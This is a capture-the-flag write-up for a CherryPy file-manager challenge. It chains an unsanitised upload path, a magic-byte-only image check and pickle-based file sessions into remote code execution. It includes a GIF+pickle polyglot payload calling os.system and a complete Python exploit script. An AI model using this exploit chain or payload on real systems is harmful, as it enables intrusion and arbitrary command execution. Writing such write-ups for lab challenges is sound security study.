# POLY — CTF Writeup

## Challenge Overview

A CherryPy-based file manager web application that allows users to register, login, and upload/download files. The flag is stored at `/3alaaameee.txt` on the server.

---

## Source Code Analysis

The application has three critical components that chain together into **Remote Code Execution (RCE)**:

### Component 1: Path Traversal in Upload (The Entry Point)

In the `upload_file` endpoint, the username from the session is used **directly without sanitization** to build the upload directory:

```python
# upload_file (line 115) — NO sanitization on username
user_upload_path = os.path.join(uploads_dir, username)
```

Meanwhile, **every other endpoint** sanitizes the username with `secure_filename()`:

```python
# uploads listing (line 132) — sanitized
safe_username = secure_filename(username)

# download (line 241) — sanitized
safe_current_user = secure_filename(current_user)
```

This means if we register with a username like `../sessions`, the upload path becomes:

```
/app/uploads/../sessions → /app/sessions/
```

We can write files **directly into CherryPy's session storage directory**.

### Component 2: Weak File Type Validation (The Bypass)

The upload endpoint uses `filetype.image_match()` to restrict uploads to images only:

```python
result = filetype.image_match(file_bytes)
if not result:
    raise cherrypy.HTTPError(400, "Only image files are allowed")
```

But `filetype` only checks **magic bytes** (the first 2–3 bytes of the file). For GIF, it checks:

```
byte[0] == 0x47 ('G')
byte[1] == 0x49 ('I')
byte[2] == 0x46 ('F')
```

Everything after those 3 bytes is **completely ignored**. We can craft a file that starts with `GIF89a` to pass the check, but contains arbitrary malicious data after the header — a **polyglot file**.

### Component 3: CherryPy File Sessions = Pickle Deserialization (The Kill)

The application uses file-based sessions:

```python
"tools.sessions.storage_type": "file",
"tools.sessions.storage_path": sessions_folder,  # /app/sessions/
```

CherryPy's file session engine stores and loads sessions using **Python's `pickle` module**. When a request comes in with a `session_id` cookie, CherryPy opens `/app/sessions/session-<session_id>` and calls `pickle.load()` on it.

**`pickle.load()` on untrusted data = arbitrary code execution.**

---

## The Exploit Chain

```
Register(username="../sessions")
         │
         ▼
Upload polyglot GIF+Pickle → written to /app/sessions/session-<id>
         │
         ▼
Request with cookie session_id=<id>
         │
         ▼
CherryPy calls pickle.load() → os.system("cp /flag /app/public/out.txt")
         │
         ▼
GET /static/out.txt → FLAG
```

---

## Step-by-Step Exploitation

### Step 1: Register with a Path Traversal Username

```
POST /register
username=../sessions&password=anything
```

The session stores `username = "../sessions"` in memory. No sanitization happens at registration — the raw string goes into the database and the session.

### Step 2: Build the GIF + Pickle Polyglot

We need a file that is simultaneously:
- A valid **GIF image** (passes `filetype.image_match()`)
- A valid **Python pickle stream** (executes code when deserialized)

Structure:

```
Bytes       | As GIF              | As Pickle
------------|---------------------|----------------------------------
GIF89a\x00  | GIF89a header ✓    | 'G' = BINFLOAT opcode (eats 8 bytes)
\x00\x000   | (width/height)     | float data + POP (discard it)
cos\n...    | (ignored)          | GLOBAL → push os.system
(S'cmd'    | (ignored)          | STRING → the shell command
\ntR.      | (ignored)          | REDUCE → call os.system(cmd), STOP
```

The key insight: the byte `G` (0x47) is both the start of "GIF" and a valid pickle opcode (`BINFLOAT`) that harmlessly consumes the next 8 bytes. After those bytes are consumed, our real pickle payload begins.

Python code to build it:

```python
cmd = "cp /3alaaameee.txt /app/public/flag.txt"
pickle_payload = b"cos\nsystem\n(S'" + cmd.encode() + b"'\ntR."
polyglot = b"GIF89a\x00\x00\x00" + b"0" + pickle_payload
```

### Step 3: Upload the Polyglot to the Sessions Directory

```
POST /upload_file
Content-Type: multipart/form-data
filename = "session-<your_session_id>"
```

The server does:
```python
user_upload_path = os.path.join("/app/uploads", "../sessions")
# Resolves to: /app/sessions/

final_path = os.path.join("/app/sessions", "session-<your_session_id>")
# File written to: /app/sessions/session-<your_session_id>
```

The polyglot is now sitting in CherryPy's session directory, disguised as a session file.

### Step 4: Trigger Pickle Deserialization

Send any HTTP request with the cookie:
```
Cookie: session_id=<your_session_id>
```

CherryPy's session middleware runs **before** any handler. It sees the cookie, opens `/app/sessions/session-<your_session_id>`, and calls `pickle.load()`. Our payload executes:

```python
os.system("cp /3alaaameee.txt /app/public/flag.txt")
```

### Step 5: Retrieve the Flag

```
GET /static/flag.txt
```

The flag is now in the public static directory, served without authentication.

---

## Dealing with a Shared Instance (Username Collisions)

Since this CTF was hosted as **one instance for all players**, the username `../sessions` might already be registered by another player (SQLite `UNIQUE` constraint on the `username` column).

### The Solution: Self-Canceling Path Bounces

The trick is to use `../sessions/../sessions` — the OS resolves it to the exact same `/app/sessions/` directory, but the **database sees a completely different string**.

**Why it works:**

```
/app/uploads/../sessions/../sessions/session-xxx
             ↓
/app/sessions/../sessions/session-xxx
             ↓
/app/sessions/session-xxx  ✓ (same result!)
```

Each intermediate `../sessions` segment goes **into** the existing `/app/sessions/` directory, then `..` comes **back out** to `/app/`. The next `/sessions` goes right back in. The final resolved path is always `/app/sessions/`.

**Important:** You can only bounce through directories that **actually exist** on the filesystem. `/app/sessions/` exists, so `../sessions/../sessions` works. But `../fakedir/..` would fail because `fakedir` doesn't exist and the kernel can't traverse through it.

### Chaining Strategy

If `../sessions` is taken, try increasing the chain:

| Username | DB String (unique) | OS Resolves To |
|---|---|---|
| `../sessions` | `../sessions` | `/app/sessions/` |
| `../sessions/../sessions` | `../sessions/../sessions` | `/app/sessions/` |
| `../sessions/../sessions/../sessions` | `../sessions/../sessions/../sessions` | `/app/sessions/` |
| `../sessions/../sessions/../sessions/../sessions` | (and so on...) | `/app/sessions/` |

**Each one is a unique string in the database**, but they all resolve to the same filesystem path. Just keep adding `/../sessions` until you find a username that isn't registered yet.

---

## Final Exploit Script

```python
import requests

TARGET = "http://<TARGET_IP>:9000"
SESSION_ID = "lahedi"  # your unique session id

# ──── Step 1: Register with path-traversal username ────
# If ../sessions is taken, chain: ../sessions/../sessions/../sessions...
s = requests.Session()
s.post(f"{TARGET}/register", data={
    "username": "../sessions/../sessions/../sessions",
    "password": "anything"
})
print("[+] Registered")

# ──── Step 2: Build GIF+Pickle polyglot ────
cmd = "cp /3alaaameee.txt /app/public/flag.txt"
pickle_payload = b"cos\nsystem\n(S'" + cmd.encode() + b"'\ntR."
polyglot = b"GIF89a\x00\x00\x00" + b"0" + pickle_payload

# ──── Step 3: Upload polyglot to /app/sessions/ ────
files = {"file": (f"session-{SESSION_ID}", polyglot, "image/gif")}
s.post(f"{TARGET}/upload_file", files=files)
print(f"[+] Polyglot uploaded to /app/sessions/session-{SESSION_ID}")

# ──── Step 4: Trigger deserialization ────
trigger = requests.Session()
trigger.cookies.set("session_id", SESSION_ID)
try:
    trigger.get(f"{TARGET}/")
except Exception:
    pass
print("[+] Deserialization triggered — RCE executed")

# ──── Step 5: Retrieve the flag ────
r = requests.get(f"{TARGET}/static/flag.txt")
print(f"[+] Flag: {r.text}")
```

---

## Summary

| Vulnerability | Where | Impact |
|---|---|---|
| Path Traversal (write) | `upload_file` — raw `username` in `os.path.join` | Write files anywhere on disk |
| Magic Byte-Only File Check | `filetype.image_match()` | Upload arbitrary content with GIF header |
| Insecure Deserialization | CherryPy file sessions use `pickle.load()` | Remote Code Execution |

**No single flaw is exploitable alone.** The path traversal can only write "image" files. The polyglot bypass only lets you upload weird files to your own folder. The pickle deserialization requires a file in a protected directory. **Only the full chain — traversal + polyglot + deserialization — achieves RCE.**

**Flag:** Read from `/3alaaameee.txt` via RCE, exfiltrated through the public static directory.
